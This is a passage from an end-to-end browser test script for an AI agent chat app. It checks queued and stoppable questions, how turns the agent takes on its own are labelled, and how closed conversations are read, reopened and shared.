  const send = stage(ada).getByRole("button", { name: "Ask", exact: true });
  await box.fill("Who pays, afterwards?");
  await send.click();
  await stage(ada).locator(".turn[data-behind]", { hasText: "Who pays, afterwards?" }).waitFor();
  await box.fill("Never mind this one");
  await send.click();
  const dropped = exchange(stage(ada), "Never mind this one");
  await dropped.and(stage(ada).locator("[data-behind]")).waitFor();
  const waitingRuns = (await runsOf(up.ada)).filter((row) => /afterwards|Never mind/.test(row.fields.text));
  assert.deepEqual(waitingRuns.map((row) => row.fields.status), ["Asked", "Asked"], "both are runs that wait");
  assert.equal(await busy.getAttribute("data-status"), "Running");
  await ada.reload();
  await stage(ada).locator(".turn[data-behind]", { hasText: "Never mind this one" }).waitFor();
  assert.equal(await stage(ada).locator(".turn[data-behind]").count(), 2, "a reload loses neither");
  await shot(ada, "15b-waiting");
  await dropped.locator("[data-stop]").click();
  await dropped.and(stage(ada).locator("[data-stopped]")).waitFor();
  // A run that is going can be stopped where the shell has a way to, and the next question is then answered.
  const going = exchange(stage(ada), "Show me everything, very slowly");
  await going.locator("[data-stop]").click();
  await going.and(stage(ada).locator("[data-stopped]")).waitFor();
  const after = exchange(stage(ada), "Who pays, afterwards?");
  await after.and(stage(ada).locator('[data-status="Done"]')).waitFor({ timeout: 40_000 });
  assert.equal(await stage(ada).locator(".turn[data-behind]").count(), 0);
  const ends = Object.fromEntries((await runsOf(up.ada)).filter((row) => row.fields.thread === apart.thread).map((row) => [row.fields.text, row.fields]));
  assert.equal(ends["Never mind this one"].model, "", "the one taken back was never put to a model");
  assert.ok(ends["Who pays, afterwards?"].ended >= ends["Show me everything, very slowly"].ended, "and the other was answered after the one before it ended");
  step("a question asked while the agent answers is a run that waits its turn, through a reload too, and can be taken back");

  // ---- What the agent does by itself, because a job on a machine ended, is not drawn as something Ada said
  const began = await up.move({ subject: "molten-runner", roles: ["runner"] }, "Run", "job-e2e", "ask_for", { asker: up.ada, forge: "home", app: APP, thread: apart.thread, wide: false, text: "On the machine, `npm test` ended with exit 0.", brief: "", only: [], moves: [] });
  assert.equal(began.http, 200, JSON.stringify(began));
  const alone = stage(ada).locator('.turn[data-run="job-e2e"]');
  await alone.and(stage(ada).locator('[data-status="Done"]')).waitFor();
  assert.notEqual(await alone.locator(".who").textContent(), await after.locator(".who").textContent(), "a turn that nobody typed names no person");
  const sides = await Promise.all([alone, after].map(async (turn) => { const [asked, whole] = await Promise.all([turn.locator(".asked").boundingBox(), turn.boundingBox()]); return Math.round(asked.x - whole.x); }));
  assert.ok(sides[0] === 0 && sides[1] > 0, `it stands on the agent's side: ${sides}`);
  await shot(ada, "15c-by-itself");
  step("a turn that the agent took by itself is drawn as the agent's, not as the person's words");

  // ---- A conversation that was closed is still its owner's to read
  await stage(ada).locator("#people").click();
  await stage(ada).locator("#close").click();
  await stage(ada).locator("#close-yes").click();
  await stage(ada).locator(`[data-session="${apart.thread}"]`).waitFor({ state: "detached" });
  await stage(ada).locator("[data-closed-fold]").click();
  await stage(ada).locator(`[data-session="${apart.thread}"][data-closed]`).click();
  await exchange(stage(ada), "Who pays, afterwards?").waitFor();
  assert.ok(await stage(ada).locator("#compose").isHidden(), "nothing more is asked in it");
  assert.ok(await stage(ada).locator("#read-only").isVisible(), "and it says why");
  await shot(ada, "16-closed");
  step("a closed conversation is under a fold in its owner's list, to read");

  // ---- And its owner's to reopen, where the shell has a way to
  if (readFileSync(new URL("../../shell/bridge.js", import.meta.url), "utf8").includes("agent.reopen")) {
    await stage(ada).locator("#reopen").click();
    await stage(ada).locator("#compose").waitFor();
    await stage(ada).locator(`[data-session="${apart.thread}"]:not([data-closed])`).waitFor();
    await until("the thread being open again", async () => (await up.read(up.person(up.ada), "Thread", apart.thread)).fields.status === "Open");
    const again = await ask(ada, "What did they ask?");
    assert.ok((await again.locator(".md").textContent()).includes("Who pays, afterwards?"), "the agent still knows what went before");
    await stage(ada).locator("#people").click();
    await rights("Bo").getByLabel("Can read").check();
    await openAgent(bo);
    await stage(bo).locator(`[data-session="${apart.thread}"]`).click();
    await stage(bo).locator(".asked .text", { hasText: "Who pays, afterwards?" }).waitFor();
    await stage(bo).locator(".asked .text", { hasText: "What did they ask?" }).waitFor();
    await shot(ada, "17-reopened");
    step("its owner reopens it, asks in it again, and shares it again with what was said before");
  } else console.log("--  reopening is not checked: this shell has no molten.agent.thread.reopen");

  console.log("\nThe Agent app works end to end.");
} finally {
  await browser?.close();
  await up.stop();
}
